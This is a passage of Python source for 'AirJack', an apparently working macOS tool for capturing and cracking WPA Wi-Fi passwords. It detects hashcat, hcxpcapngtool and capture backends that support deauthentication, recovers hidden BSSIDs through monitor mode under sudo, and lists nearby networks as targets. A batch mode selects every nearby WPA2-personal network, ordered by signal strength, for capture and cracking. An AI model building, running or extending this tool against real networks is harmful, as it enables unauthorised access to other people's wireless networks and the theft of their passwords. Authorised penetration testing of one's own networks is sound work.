                raise ValueError(f'Hashcat not found: {self.hashcat_path}')
            return
        # Priority order:
        # 1. Command-line arguments (--hashcat-path, --airsnare-path)
        # 2. Config file values
        # 3. Smart detection (Homebrew-first, then manual builds)
        # 4. Hardcoded fallback defaults

        # Capture backend selection: prefer explicit choice, otherwise auto preferring zizzania
        preferred_capture = (self.args.capture_tool.lower()
                             if getattr(self.args, 'capture_tool', None)
                             else None)

        # Paths
        z_path = self.args.zizzania_path or find_tool_path('zizzania', manual_locations=[
            join(BASE_DIR, 'zizzania', 'src', 'zizzania')
        ]) or join(expanduser('~'), 'zizzania', 'src', 'zizzania')
        a_path = self.args.airsnare_path or find_tool_path('airsnare', manual_locations=[
            join(BASE_DIR, 'airsnare', 'src', 'airsnare')
        ]) or join(expanduser('~'), 'airsnare', 'src', 'airsnare')

        # Decide capture tool (prefer airsnare — actively maintained)
        if preferred_capture:
            self.capture_tool = preferred_capture
        elif (self.batch_mode and not self.args.deauth
              and not self.args.airsnare_path and not self.args.zizzania_path):
            self.capture_tool = 'tcpdump'
        else:
            self.capture_tool = 'airsnare' if is_executable(a_path) else 'zizzania'

        # Assign capture path
        if self.capture_tool == 'zizzania':
            self.capture_path = z_path
        elif self.capture_tool == 'tcpdump':
            self.capture_path = shutil.which('tcpdump') or '/usr/sbin/tcpdump'
            if self.args.deauth:
                raise ValueError("tcpdump supports passive capture. Use a deauth-capable backend for -d.")
            self.log.info("Using packet-buffered tcpdump for batch passive capture.")
        else:
            self.capture_path = a_path

        # Enforce requested backend presence
        if preferred_capture == 'zizzania' and not is_executable(self.capture_path):
            self.log.error(f"Requested capture tool 'zizzania' not found at {self.capture_path}")
            if not self.args.ignore_missing:
                sys.exit(1)
        if preferred_capture == 'airsnare' and not is_executable(self.capture_path):
            self.log.error(f"Requested capture tool 'airsnare' not found at {self.capture_path}")
            if not self.args.ignore_missing:
                sys.exit(1)

        # If auto-selected airsnare because zizzania missing, log hint
        if not preferred_capture and self.capture_tool == 'airsnare':
            if not is_executable(z_path):
                self.log.info("zizzania not found; falling back to airsnare. Build zizzania to use it by default.")

        if self.args.hashcat_path:
            self.hashcat_path = self.args.hashcat_path
        else:
            detected = find_tool_path('hashcat')
            self.hashcat_path = detected or join(expanduser('~'), 'hashcat', 'hashcat')

        # hcxpcapngtool converts pcap → hashcat-22000; detect early so the error
        # is shown at startup rather than after a 10-minute capture session.
        self.hcxpcapngtool_path = shutil.which('hcxpcapngtool') or 'hcxpcapngtool'

        # Validate tool paths if not in dry_run mode
        if not self.args.dry_run:
            missing_tools = []

            if not self.args.capture_only and self.args.mode != 3 and not exists(self.hashcat_path):
                missing_tools.append(f"hashcat: {self.hashcat_path}")
                homebrew_hashcat = find_tool_path('hashcat')
                if homebrew_hashcat:
                    self.log.info(f"Hint: Found hashcat at {homebrew_hashcat}")
                    self.log.info(f"Use --hashcat-path {homebrew_hashcat} or add to config file")

            if not is_executable(self.capture_path):
                missing_tools.append(f"{self.capture_tool}: {self.capture_path}")
                found_airsnare = find_tool_path('airsnare')
                found_zizzania = find_tool_path('zizzania')
                if found_zizzania:
                    self.log.info(f"Hint: Found zizzania at {found_zizzania}")
                    self.log.info(f"Use --zizzania-path {found_zizzania} or add to config file")
                if found_airsnare:
                    self.log.info(f"Hint: Found airsnare at {found_airsnare}")
                    self.log.info(f"Use --airsnare-path {found_airsnare} or add to config file")

            # Check hcxpcapngtool separately — it is only needed after capture,
            # but missing it wastes the entire capture session.
            if not shutil.which('hcxpcapngtool'):
                missing_tools.append("hcxpcapngtool (from hcxtools): not found in PATH")

            if missing_tools:
                self.log.error("Missing required tools:")
                for tool in missing_tools:
                    self.log.error(f"  - {tool}")
                self.log.error("")
                self.log.error("Solutions:")
                self.log.error("  brew tap rtulke/airsnare && brew install airsnare hashcat hcxtools")
                if not self.args.ignore_missing:
                    sys.exit(1)

        self.log.debug(f"Using hashcat: {self.hashcat_path}")
        self.log.debug(f"Using hcxpcapngtool: {self.hcxpcapngtool_path}")
        self.log.debug(f"Using capture backend ({self.capture_tool}): {self.capture_path}")

    def resolve_interface(self) -> Optional[str]:
        """Determine which Wi-Fi interface to use (with interactive fallback)."""
        if self.resolved_interface:
            return self.resolved_interface

        # CLI override
        if self.args.interface:
            self.resolved_interface = self.args.interface
            return self.resolved_interface

        # Auto-detected default
        if self.default_interface:
            self.resolved_interface = self.default_interface
            return self.resolved_interface

        # CoreWLAN current interface
        try:
            cw_iface = self.cwlan_interface.interfaceName()
            if cw_iface:
                self.resolved_interface = cw_iface
                return self.resolved_interface
        except Exception:
            pass

        # Interactive selection from detected interfaces
        candidates = list_wifi_interfaces_mac()
        if len(candidates) == 1:
            self.resolved_interface = candidates[0]
            return self.resolved_interface
        elif len(candidates) > 1:
            if self.batch_mode:
                self.log.error("Multiple Wi-Fi interfaces found. Select one with -i INTERFACE.")
                return None
            print("\nDetected Wi-Fi interfaces:")
            for idx, name in enumerate(candidates, start=1):
                print(f"  {idx}) {name}")
            try:
                choice = input(f"Select interface [1-{len(candidates)}] (default 1): ").strip()
                if choice == "":
                    self.resolved_interface = candidates[0]
                else:
                    sel = int(choice)
                    if sel < 1 or sel > len(candidates):
                        self.log.error("Invalid selection, falling back to first interface.")
                        self.resolved_interface = candidates[0]
                    else:
                        self.resolved_interface = candidates[sel - 1]
                return self.resolved_interface
            except (ValueError, EOFError, KeyboardInterrupt):
                self.log.error("Interface selection cancelled or invalid, using first candidate.")
                self.resolved_interface = candidates[0]
                return self.resolved_interface

        # Last resort
        self.resolved_interface = "en0"
        return self.resolved_interface

    @staticmethod
    def _is_macos_15_plus() -> bool:
        """True on macOS 15 (Sequoia) or later, where CoreWLAN redacts BSSIDs."""
        try:
            return int(platform.mac_ver()[0].split('.')[0]) >= 15
        except Exception:
            return False

    def _note_bssid_source(self) -> None:
        """Tell the user, once, where BSSIDs will actually come from."""
        if self._is_macos_15_plus():
            self.log.info("macOS 15+/26: BSSIDs are recovered via monitor mode during "
                          "the scan (this needs sudo and briefly drops Wi-Fi).")

    def _recover_bssids_via_monitor(self, channels) -> list:
        """Recover CoreWLAN-redacted BSSIDs (macOS 15+/26) via monitor mode.

        Tries an in-process RFMON scan first — on machines where /dev/bpf is
        accessible without root (e.g. Wireshark's ChmodBPF) this avoids a sudo
        prompt entirely — and falls back to re-invoking this file under sudo.
        Returns a list of {bssid, ssid, channel} dicts.
        """
        try:
            iface_name = self.cwlan_interface.interfaceName()
        except Exception:
            iface_name = self.resolve_interface() or "en0"
        chan_list = sorted(set(channels)) if channels else None

        # Remember the current network so run()'s finally-block can reconnect.
        try:
            cur = self.cwlan_interface.ssid()
            if cur and not self.saved_ssid:
                self.saved_ssid = cur
        except Exception:
            pass

        # 1) In-process attempt — only worth trying (it disassociates Wi-Fi and
        # spins up tcpdump) when RFMON can actually succeed unprivileged: we are
        # already root, or /dev/bpf* is readable (e.g. Wireshark's ChmodBPF).
        # Otherwise skip straight to sudo to avoid a doomed Wi-Fi drop.
        can_inprocess = (hasattr(os, "geteuid") and os.geteuid() == 0) or \
            any(os.access(f"/dev/bpf{i}", os.R_OK) for i in range(8))
        if can_inprocess:
            self.log.info("Recovering BSSIDs via monitor mode (this briefly drops Wi-Fi)...")
            try:
                results = monitor_bssid_scan(interface=iface_name, channels=chan_list)
            except Exception as e:
                self.log.debug(f"In-process monitor scan failed: {e}")
                results = []
            if results:
                return results

        # 2) Privileged fallback: re-invoke airjack under sudo.
        self.log.warning("Monitor mode needs elevated privileges here; requesting sudo "
                         "(this is the same elevation the capture step uses)...")
        if not self.sudo_session.ensure():
            return []

        # The child runs as root but must import scapy/CoreWLAN, which are often
        # installed only for the invoking user (pip --user or a venv) and are
        # NOT on root's default import path. Pass the interpreter's own
        # site-packages via PYTHONPATH and tell sudo to preserve it, otherwise
        # the child fails at `import CoreWLAN`/`import scapy`.
        import site
        py_paths = [p for p in sys.path if p and 'site-packages' in p]
        try:
            py_paths.append(site.getusersitepackages())
        except Exception:
            pass
        env = dict(os.environ)
        env['PYTHONPATH'] = os.pathsep.join(
            dict.fromkeys(filter(None, py_paths + [env.get('PYTHONPATH', '')])))

        script = os.path.abspath(__file__)
        cmd = ["sudo", "--preserve-env=PYTHONPATH", "-n", sys.executable, script,
               "--mon-bssid-scan", "-i", iface_name]
        if chan_list:
            cmd += ["--mon-channels", ",".join(str(c) for c in chan_list)]
        try:
            proc = subprocess.run(cmd, capture_output=True, text=True, timeout=150, env=env)
        except subprocess.TimeoutExpired:
            self.log.error("Monitor-mode scan timed out.")
            return []
        out = (proc.stdout or "").strip()
        if not out:
            self.log.error("Monitor-mode scan produced no output. "
                           f"{(proc.stderr or '').strip()[:200]}")
            return []
        try:
            data = json.loads(out.splitlines()[-1])
        except Exception as e:
            self.log.error(f"Could not parse monitor-scan output: {e}")
            self.log.debug(f"stdout={out!r} stderr={(proc.stderr or '')!r}")
            return []
        if not data.get("ok"):
            self.log.error(f"Monitor-mode scan error: {data.get('error')}")
        return data.get("bssids", []) or []

    def _merge_recovered_bssids(self, recovered) -> None:
        """Fill missing BSSIDs on self.networks from monitor-mode results,
        matching by SSID and channel and falling back to a
        channel-only match for hidden SSIDs."""
        missing_before = sum(1 for n in self.networks if not n['bssid'])
        by_ssid = {}
        for r in recovered:
            ssid = r.get('ssid')
            if ssid:
                by_ssid.setdefault(ssid, []).append(r)
        # Seed with BSSIDs CoreWLAN already provided (lowercased, as recovered
        # entries are), so a recovered duplicate is never assigned to a second,
        # different network on a mixed/rescan pass.
        used = {n['bssid'].lower() for n in self.networks if n['bssid']}
        matched = 0
        for net in self.networks:
            if net['bssid']:
                continue
            cands = by_ssid.get(net['ssid'], [])
            pick = None
            for r in cands:                      # same SSID + same channel
                if r['bssid'] not in used and r.get('channel') == net['channel_number']:
                    pick = r
                    break
            if pick is None and (not net['ssid'] or net['ssid'] == "<hidden>"):
                # Hidden SSID only: match by channel, but ONLY to a recovered AP
                # that is itself hidden (ssid-less). We must not grab a named
                # AP's BSSID here — that would aim the capture at the wrong AP.
                # If no hidden AP is on this channel, leave it unresolved.
                pick = next((r for r in recovered
                             if r['bssid'] not in used
                             and not r.get('ssid')
                             and r.get('channel') == net['channel_number']), None)
            if pick is not None:
                net['bssid'] = pick['bssid'].upper()
                used.add(pick['bssid'])
                matched += 1

        # Add APs seen only via monitor mode. In the denied/timeout path CoreWLAN
        # redacts SSIDs, so the SSID-based fill above cannot match named APs and
        # they would be dropped. Rather than guess a channel match onto a redacted
        # placeholder (which would risk targeting the wrong AP), we surface the
        # real beacon data directly: any recovered AP with a real SSID + BSSID
        # that was not used to fill an existing entry becomes its own entry.
        added = 0
        leftovers = [r for r in recovered if r.get('ssid') and r['bssid'] not in used]
        if leftovers:
            chan_objs = {}
            try:
                for cw in (self.cwlan_interface.supportedWLANChannels() or []):
                    chan_objs.setdefault(cw.channelNumber(), cw)
            except Exception:
                pass
            for r in leftovers:
                ch = r.get('channel')
                channel_object = chan_objs.get(ch)
                self.networks.append({
                    'ssid': r['ssid'],
                    'bssid': r['bssid'].upper(),
                    'rssi': r.get('rssi'),
                    'channel_object': channel_object,
                    'channel_number': ch if isinstance(ch, int) else '-',
                    'channel_band': channel_object.channelBand() if channel_object else None,
                    'security': 'Unknown',
                })
                used.add(r['bssid'])
                added += 1

        self.log.info(f"Recovered {matched}/{missing_before} redacted BSSID(s) via "
                      f"monitor mode; added {added} seen only in monitor mode.")

    def request_location_permission(self) -> bool:
        """Request permission to use location services for WiFi scanning.

        Returns:
            bool: True if authorized, False otherwise
        """
        # macOS never shows the Location Services prompt to a root process, and
        # a sudo run is attributed to root rather than the terminal app — so no
        # entry is created. The main process must run unprivileged; AirJack
        # elevates only the capture backend later.
        if hasattr(os, "geteuid") and os.geteuid() == 0:
            self.log.warning("Running as root (sudo): macOS will not present the Location "
                             "Services prompt for a root process, so no entry is created.")
            self.log.warning("Run AirJack WITHOUT sudo — it requests elevation only for the "
                             "capture backend when it is actually needed.")

        # Initialize CoreLocation. A delegate must be set and the run loop must
        # be serviced (see the wait loop below) or the prompt never appears and
        # no Location Services entry is created (issue #11). Keep a strong
        # reference to the delegate so it is not garbage-collected mid-request.
        location_manager = CoreLocation.CLLocationManager.alloc().init()
        self._location_delegate = _AirJackLocationDelegate.alloc().init()
        location_manager.setDelegate_(self._location_delegate)

        # Check if location services are enabled
        if not location_manager.locationServicesEnabled():
            self.log.error("Location services are disabled. Please enable them and try again.")
            self.log.error("Go to: System Settings > Privacy & Security > Location Services")
            return False

        # Check current authorization status before requesting
        current_status = location_manager.authorizationStatus()
        self.log.debug(f"Current authorization status: {current_status}")

        # Handle None case early (can happen on some macOS versions)
        if current_status is None:
            self.log.warning("Unable to determine current authorization status (returned None)")
            self.log.warning("This may indicate a macOS system issue. Proceeding with authorization request...")
            # Don't return False here, continue with the request
        elif current_status in [3, 4]:  # 3 = always, 4 = when in use
            # Authorized is all we need: it de-randomizes CoreWLAN SSIDs. BSSIDs
            # (redacted on macOS 15+/26) are recovered separately via monitor
            # mode in scan_networks, so we no longer gate on a BSSID pre-check.
            self.log.info(f"Location Services authorized (status {current_status}).")
            self._note_bssid_source()
            return True
        elif current_status == 2:  # denied
            if self._is_macos_15_plus():
                self.log.warning("Location Services previously denied; continuing with "
                                 "monitor-mode BSSID recovery (SSID names may be randomized).")
                self.log.warning("For accurate SSID names: System Settings > Privacy & "
                                 "Security > Location Services.")
                self._note_bssid_source()
                return True
            self.log.error("Location services access was previously denied.")
            self.log.error("Please enable it in: System Settings > Privacy & Security > Location Services")
            self.log.error("Look for your terminal app (Terminal, iTerm2, etc.) and enable it.")
            return False
        elif current_status == 1:  # restricted
            self.log.error("Location services access is restricted (possibly by parental controls).")
            return False

        # Not-yet-decided (status 0/None): request authorization. The authorized
        # (3/4) and denied (2) cases already returned above.
        self.log.info("Requesting authorization for location services (required for WiFi scanning)...")
        self.log.info("A permission popup should appear. If it doesn't appear within 10 seconds:")
        self.log.info("1. Check System Settings > Privacy & Security > Location Services")
        self.log.info("2. Look for your terminal app and ensure it's enabled")
        self.log.info("3. On macOS 15+, you may need to manually add your terminal app to Location Services")
        location_manager.requestWhenInUseAuthorization()

        # Wait for location services to be authorized
        max_wait = self.args.auth_timeout if self.args.auth_timeout is not None else 60
        for i in range(max_wait):
            authorization_status = location_manager.authorizationStatus()
            self.log.debug(f"Loop {i}: authorization_status = {authorization_status}")

            # Handle None case (can happen on some macOS versions)
            if authorization_status is None:
                self.log.warning("Authorization status returned None, attempting to continue...")
                # Try one more time after a short delay
                sleep(2)
                authorization_status = location_manager.authorizationStatus()
                if authorization_status is None:
                    self.log.error("Cannot determine authorization status. Please check:")
                    self.log.error("1. System Settings > Privacy & Security > Location Services")
                    self.log.error("2. Ensure your terminal app (Terminal/iTerm2) has Location Services enabled")
                    self.log.error("3. Try running from a different terminal or with different permissions")
                    return False

            # 0 = not determined, 1 = restricted, 2 = denied, 3 = authorized always, 4 = authorized when in use
            if authorization_status in [3, 4]:
                self.log.info("Location Services authorized, continuing...")
                self._note_bssid_source()
                return True


            # Denied during wait: on macOS 15+/26 we can still recover BSSIDs via
            # monitor mode, so proceed — only the SSID names may be randomized.
            if authorization_status == 2:
                if self._is_macos_15_plus():
                    self.log.warning("Location denied; continuing with monitor-mode BSSID "
                                     "recovery (SSID names may be randomized).")
                    self._note_bssid_source()
                    return True
                self.log.error("Location services access was denied during authorization request.")
                self.log.error("Please enable it in: System Settings > Privacy & Security > Location Services")
                return False

            if i == max_wait - 1:
                # Timeout reached with no decision. On macOS 15+/26 this is not
                # fatal: BSSIDs come from monitor mode regardless, and CoreWLAN
                # still returns usable (if possibly randomized) SSIDs.
                if self._is_macos_15_plus():
                    self.log.warning("No Location Services decision within timeout — "
                                     "continuing. BSSIDs will be recovered via monitor "
                                     "mode; SSID names may be approximate.")
                    self._note_bssid_source()
                    return True
                self.log.error("Authorization timeout - Location Services are not working properly.")
                self.log.error("Open System Settings > Privacy & Security > Location Services, "
                               "enable it, then re-run.")
                self.log.error(f"Final authorization status: {authorization_status}")
                return False

            # Service the run loop for ~1s instead of a blind sleep(). This is
            # what lets CoreLocation present the prompt and deliver the delegate
            # callback; a plain sleep() would starve the run loop and the prompt
            # would never appear (issue #11).
            NSRunLoop.currentRunLoop().runUntilDate_(
                NSDate.dateWithTimeIntervalSinceNow_(1.0)
            )
            if i % 5 == 0 and i > 0:
                self.log.info(f"Waiting for authorization... ({i}/{max_wait}s)")

        return False

    def disconnect_from_network(self) -> Tuple[bool, Optional[str]]:
        """Disconnect from current WiFi network.

        Returns:
            Tuple[bool, Optional[str]]: (success, current_ssid)
                - success: True if disconnected successfully
                - current_ssid: Name of the network we were connected to (None if not connected)
        """
        try:
            # Get current SSID before disconnecting
            current_ssid = self.cwlan_interface.ssid()

            if current_ssid:
                self.log.info(f"Disconnecting from '{current_ssid}'...")
            else:
                self.log.info("Not currently connected to any network")
                return True, None

            # Disassociate from current network
            self.cwlan_interface.disassociate()

            # Wait a moment for disconnection to complete
            sleep(1)

            # Verify disconnection
            new_ssid = self.cwlan_interface.ssid()
            if new_ssid is None:
                self.log.info("Successfully disconnected")
                return True, current_ssid
            else:
                self.log.warning(f"Still connected to '{new_ssid}'")
                return False, current_ssid

        except Exception as e:
            self.log.error(f"Error disconnecting: {e}")
            return False, None

    def reconnect_to_network(self, ssid: str) -> bool:
        """Reconnect to a specific WiFi network after capture.

        Retries up to 3 times with increasing delays because macOS needs several
        seconds to release the interface from RFMON mode after AirSnare exits.
        Falls back to networksetup if CoreWLAN association keeps returning -3900.

        Args:
            ssid: Network name to reconnect to

        Returns:
            bool: True if reconnection successful, False otherwise
        """
        if not ssid:
            return False

        max_retries = 3
        for attempt in range(max_retries):
            # Delays: 5 s, 8 s, 11 s — gives macOS time to exit RFMON on each retry.
            delay = 5 + attempt * 3
            if attempt == 0:
                self.log.info(f"Waiting {delay}s for interface to leave RFMON mode...")
            else:
                self.log.info(f"Reconnect attempt {attempt + 1}/{max_retries} (waiting {delay}s)...")
            sleep(delay)

            try:
                self.log.info(f"Attempting to reconnect to '{ssid}'...")

                scan_results, error = self.cwlan_interface.scanForNetworksWithName_error_(ssid, None)
                if error:
                    self.log.warning(f"Scan error on attempt {attempt + 1}: {error}")
                    continue

                if not scan_results or len(scan_results) == 0:
                    self.log.warning(f"Network '{ssid}' not in range on attempt {attempt + 1}")
                    continue

                target_network = None
                for network in scan_results:
                    target_network = network
                    break

                if not target_network:
                    continue

                # macOS uses Keychain credentials automatically when password=None.
                success, error = self.cwlan_interface.associateToNetwork_password_error_(
                    target_network, None, None
                )
                if error:
                    self.log.warning(f"Association failed on attempt {attempt + 1}: {error}")
                    continue

                self.log.info(f"Successfully reconnected to '{ssid}'")
                return True

            except Exception as e:
                self.log.warning(f"Reconnect attempt {attempt + 1} exception: {e}")
                continue

        # All CoreWLAN attempts failed.
        # Persistent -3900 errors mean the interface is still in RFMON or stuck
        # in a transitional state.  Power-cycle WiFi to force it back to managed
        # mode before trying to associate.
        iface = self.resolve_interface() or "en0"
        self.log.info("Attempting automatic monitor-mode exit via WiFi power cycle...")
        try:
            # Remove the monitor-mode mediaopt flag (harmless if not set; needs root)
            subprocess.run(["ifconfig", iface, "-mediaopt", "monitor"],
                           capture_output=True, timeout=5)
            subprocess.run(["networksetup", "-setairportpower", iface, "off"],
                           capture_output=True, timeout=10)
            sleep(2)
            subprocess.run(["networksetup", "-setairportpower", iface, "on"],
                           capture_output=True, timeout=10)
            sleep(3)
            self.log.info("WiFi power cycle complete — retrying connection...")
        except Exception as e:
            self.log.warning(f"Power cycle failed: {e}")

        # networksetup fallback — talks to the Wi-Fi daemon directly, bypasses
        # CoreWLAN's -3900 state.
        self.log.warning("Trying networksetup to associate...")
        try:
            result = subprocess.run(
                ["networksetup", "-setairportnetwork", iface, ssid],
                capture_output=True, text=True, timeout=15
            )
            if result.returncode == 0 and "Failed" not in result.stdout:
                self.log.info(f"Reconnected to '{ssid}' via networksetup")
                return True
            self.log.warning(f"networksetup failed: {result.stdout or result.stderr}")
        except Exception as e:
            self.log.warning(f"networksetup fallback exception: {e}")

        # Last resort: restart airportd.  After RFMON the WiFi daemon can get
        # stuck in a state where even airport/networksetup can't scan or
        # associate — restarting it clears that state completely.
        # sudo -n uses the credential cache from the earlier sudo -v call.
        self.log.info("Restarting WiFi daemon (airportd) to clear RFMON state...")
        try:
            subprocess.run(["sudo", "-n", "killall", "airportd"],
                           capture_output=True, timeout=5)
            sleep(4)  # airportd takes a moment to restart
            subprocess.run(["networksetup", "-setairportpower", iface, "on"],
                           capture_output=True, timeout=10)
            sleep(3)
            result = subprocess.run(
                ["networksetup", "-setairportnetwork", iface, ssid],
                capture_output=True, text=True, timeout=15
            )
            if result.returncode == 0 and "Failed" not in result.stdout:
                self.log.info(f"Reconnected to '{ssid}' after daemon restart")
                return True
            self.log.warning(f"Post-restart connect failed: {result.stdout or result.stderr}")
        except Exception as e:
            self.log.warning(f"airportd restart failed: {e}")

        self.log.warning(f"Could not reconnect to '{ssid}'. Please reconnect manually.")
        self.log.warning(f"  sudo networksetup -setairportnetwork {iface} \"{ssid}\"")
        return False

    def colorize_rssi(self, rssi: int) -> str:
        """Colorize RSSI values based on signal strength.
        
        Args:
            rssi: Signal strength in dBm
            
        Returns:
            str: Colorized RSSI string
        """
        if rssi is None:
            return "-"
        if rssi > -60:
            # Green for strong signal
            return f"\033[92m{rssi}\033[0m"
        elif rssi > -80:
            # Yellow for moderate signal
            return f"\033[93m{rssi}\033[0m"
        else:
            # Red for weak signal
            return f"\033[91m{rssi}\033[0m"
    
    def scan_networks(self) -> bool:
        """Scan for WiFi networks and display them.

        Returns:
            bool: True if successful, False otherwise
        """
        self.log.info("Scanning for networks...")

        # Scan for networks
        try:
            scan_results, error = self.cwlan_interface.scanForNetworksWithName_error_(None, None)
            if error:
                error_str = str(error)

                # Check for "Resource busy" error (NSPOSIXErrorDomain Code=16)
                if "Code=16" in error_str or "Resource busy" in error_str:
                    self.log.warning("WiFi interface is busy (likely connected to a network)")

                    # Get current SSID
                    current_ssid = self.cwlan_interface.ssid()
                    if current_ssid:
                        self.log.warning(f"Currently connected to: '{current_ssid}'")

                    # Ask user if they want to disconnect
                    if self.batch_mode:
                        self.log.info("Temporarily disconnecting to free the Wi-Fi interface...")
                        user_input = 'y'
                    else:
                        print("\n" + "="*70)
                        print("⚠️  WiFi Interface Busy")
                        print("="*70)
                        print("\nThe WiFi interface is currently in use.")
                        if current_ssid:
                            print(f"Connected to: {current_ssid}")
                        print("\nTo scan for networks, we need to disconnect temporarily.")
                        print("You can reconnect after the scan completes.")
                        print("\nDisconnect and continue? [y/N]: ", end="", flush=True)
                        try:
                            user_input = input().strip().lower()
                        except (KeyboardInterrupt, EOFError):
                            print("\nAborted by user")
                            return False

                    if user_input == 'y':
                        # Disconnect from network
                        success, saved_ssid = self.disconnect_from_network()
                        if not success:
                            self.log.error("Failed to disconnect from network")
                            return False

                        # Store the SSID for later reconnection
                        if not self.saved_ssid:
                            self.saved_ssid = saved_ssid

                        # Wait longer for interface to become free (macOS needs time to release the interface)
                        self.log.info("Waiting for interface to become available...")
                        sleep(5)

                        # Try scanning with retries
                        max_retries = 3
                        scan_results = None
                        error = None

                        for retry in range(max_retries):
                            if retry > 0:
                                self.log.info(f"Retry {retry}/{max_retries-1}...")
                                sleep(3)

                            scan_results, error = self.cwlan_interface.scanForNetworksWithName_error_(None, None)

                            if error:
                                error_str = str(error)
                                if "Code=16" in error_str or "Resource busy" in error_str:
                                    # Still busy, try again
                                    if retry < max_retries - 1:
                                        continue
                                    else:
                                        self.log.error("Interface still busy after disconnect and retries")
                                        self.log.error("This may be a macOS system issue.")
                                        self.log.error("\nWorkaround:")
                                        self.log.error("1. Manually turn off WiFi in System Settings")
                                        self.log.error("2. Wait 5 seconds")
                                        self.log.error("3. Turn WiFi back on")
                                        self.log.error("4. Run this tool again")
                                        return False
                                else:
                                    # Different error
                                    self.log.error(f"Error scanning after disconnect: {error}")
                                    return False
                            else:
                                # Success!
                                break

                        if error:
                            return False
                    else:
                        self.log.info("Scan cancelled by user")
                        print("\nAlternatives:")
                        print("1. Manually disconnect from WiFi in System Settings")
                        print("2. Use 'networksetup -setairportpower <interface> off' to disable WiFi")
                        print("3. Run this tool when not connected to any network")
                        return False
                else:
                    # Different error
                    self.log.error(f"Error scanning for networks: {error}")
                    return False
        except Exception as e:
            self.log.error(f"Exception during network scan: {e}")
            return False

        # Parse scan results and display in a table
        table = PrettyTable(['Number', 'Name', 'BSSID', 'RSSI', 'Channel', 'Security'])
        self.networks = []

        if scan_results is not None and len(scan_results) > 0:
            for result in scan_results:
                try:
                    # Store relevant network information
                    security_match = re.search(r'security=(.*?)(,|$)', str(result))
                    security = security_match.group(1) if security_match else "Unknown"

                    # BSSID may be None on macOS 15+/26 (CoreWLAN redaction);
                    # keep the entry and recover the BSSID via monitor mode
                    # after the scan instead of dropping it here.
                    bssid = result.bssid()

                    # wlanChannel() returns a CWChannel object; channelNumber() extracts
                    # the integer. result.channel() is deprecated and returns a CWChannel
                    # object (not an int) on macOS 14+, which breaks PrettyTable display.
                    cw_channel = result.wlanChannel()
                    network_info = {
                        'ssid': result.ssid() or "<hidden>",
                        'bssid': bssid,
                        'rssi': result.rssiValue(),
                        'channel_object': cw_channel,
                        'channel_number': cw_channel.channelNumber() if cw_channel else '-',
                        'channel_band': cw_channel.channelBand() if cw_channel else None,
                        'security': security
                    }
                    self.networks.append(network_info)
                except Exception as e:
                    self.log.warning(f"Error parsing network: {e}")
                    continue

            # Recover BSSIDs that CoreWLAN redacted to None (macOS 15+/26).
            missing = [n for n in self.networks if not n['bssid']]
            if missing and self._is_macos_15_plus():
                self.log.info(f"{len(missing)}/{len(self.networks)} network(s) have no "
                              "BSSID (macOS redaction); recovering via monitor mode...")
                chans = sorted({n['channel_number'] for n in self.networks
                                if isinstance(n['channel_number'], int)})
                recovered = self._recover_bssids_via_monitor(chans)
                if recovered:
                    self._merge_recovered_bssids(recovered)

            # Drop entries whose BSSID could not be resolved — capture needs it.
            unresolved = [n for n in self.networks if not n['bssid']]
            if unresolved:
                self.log.warning(f"{len(unresolved)} network(s) had no obtainable BSSID "
                                 "and were hidden from the list.")
                self.networks = [n for n in self.networks if n['bssid']]

            if not self.networks:
                self.log.error("No networks with a usable BSSID were found.")
                if self._is_macos_15_plus():
                    self.log.error("Monitor-mode recovery returned nothing — make sure "
                                   "Wi-Fi is on, then re-run (it needs sudo).")
                return False

            # Sort by RSSI descending; guard against None (some entries return None
            # for rssiValue() when the scan result is partially formed).
            self.networks = sorted(
                self.networks,
                key=lambda x: x['rssi'] if x['rssi'] is not None else -999,
                reverse=True
            )

            # Add sorted networks to table
            for i, network in enumerate(self.networks):
                colorized_rssi = self.colorize_rssi(network['rssi'])
                table.add_row([
                    i + 1, 
                    network['ssid'], 
                    network['bssid'], 
                    colorized_rssi, 
                    network['channel_number'], 
                    network['security']
                ])
                
            print("\n" + str(table))
            return True
        else:
            self.log.error("No networks found or an error occurred.")
            return False
    
    def select_network(self) -> int:
        """Let user select a network to crack.

        Returns:
            int: Index of selected network, -1 if canceled, -2 if retry requested
        """
        if not self.networks:
            self.log.error("No networks available to select.")
            return -1

        try:
            if self.args.network_index is not None:
                x = int(self.args.network_index) - 1
                if x < 0 or x >= len(self.networks):
                    self.log.error(f"Invalid network index: {x+1}. Must be between 1 and {len(self.networks)}")
                    return -1
            else:
                user_input = input('\nSelect a network (1-{}, r=rescan, q=quit): '.format(len(self.networks))).strip().lower()

                # Check for quit
                if user_input == 'q':
                    self.log.info("Operation canceled by user.")
                    return -1

                # Check for retry
                if user_input == 'r':
                    self.log.info("Rescanning for networks...")
                    return -2

                # Try to parse as number
                try:
                    x = int(user_input) - 1
                    if x < 0 or x >= len(self.networks):
                        self.log.error(f"Invalid selection. Must be between 1 and {len(self.networks)}")
                        return -1
                    return x
                except ValueError:
                    self.log.error("Invalid input. Enter a number (1-{}), 'r' to rescan, or 'q' to quit.".format(len(self.networks)))
                    return -1

            return x
        except (ValueError, EOFError, KeyboardInterrupt):
            self.log.error("\nInvalid input or interrupted.")
            return -1

    @staticmethod
    def _base_ssid(ssid: str) -> str:
        return re.sub(r'[_\- ]?5g(?:hz)?$', '', ssid, flags=re.IGNORECASE)

    def select_batch_networks(self) -> List[Dict[str, Any]]:
        """Select BSSIDs across both Wi-Fi bands, then sort by RSSI."""
        excluded = {self._base_ssid(ssid) for ssid in self.args.exclude_ssid}
        requested = set(self.args.batch or [])
        selected = []
        for network in self.networks:
            if not network.get('bssid'):
                continue
            if requested and network['bssid'].lower() not in requested:
                continue
            ssid = network['ssid']
            base_ssid = self._base_ssid(ssid)
            if base_ssid in excluded:
                self.log.info(f"Skipping excluded SSID: {ssid}")
                continue
            security = network.get('security', '').lower()
            if security in ('open', 'none') or 'enterprise' in security:
                self.log.info(f"Skipping network without a WPA personal password: {ssid}")
                continue
            if 'wpa3' in security and 'wpa2' not in security:
                self.log.info(f"Skipping WPA3-only network: {ssid}")
                continue
            selected.append(network)
        return sorted(
            selected,
            key=lambda network: network['rssi'] if network['rssi'] is not None else -999,
            reverse=True,
        )

    @staticmethod
    def _save_batch_results(path: str, results: List[Dict[str, Any]],
                            progress: Optional[Dict[str, Any]] = None) -> None:
        summary = {'results': results}
        if progress is not None:
            summary.update(progress)
        atomic_json(path, summary, backup=False)

    def _batch_config(self):
        names = ('mode', 'wordlist', 'pattern', 'capture_tool', 'interface',
                 'capture_timeout', 'handshake_grace', 'exclude_ssid', 'capture_file', 'hashcat_file',
                 'hashcat_path', 'airsnare_path', 'zizzania_path',
                 'bruteforce_fallback', 'fallback_min_digits', 'fallback_max_digits',
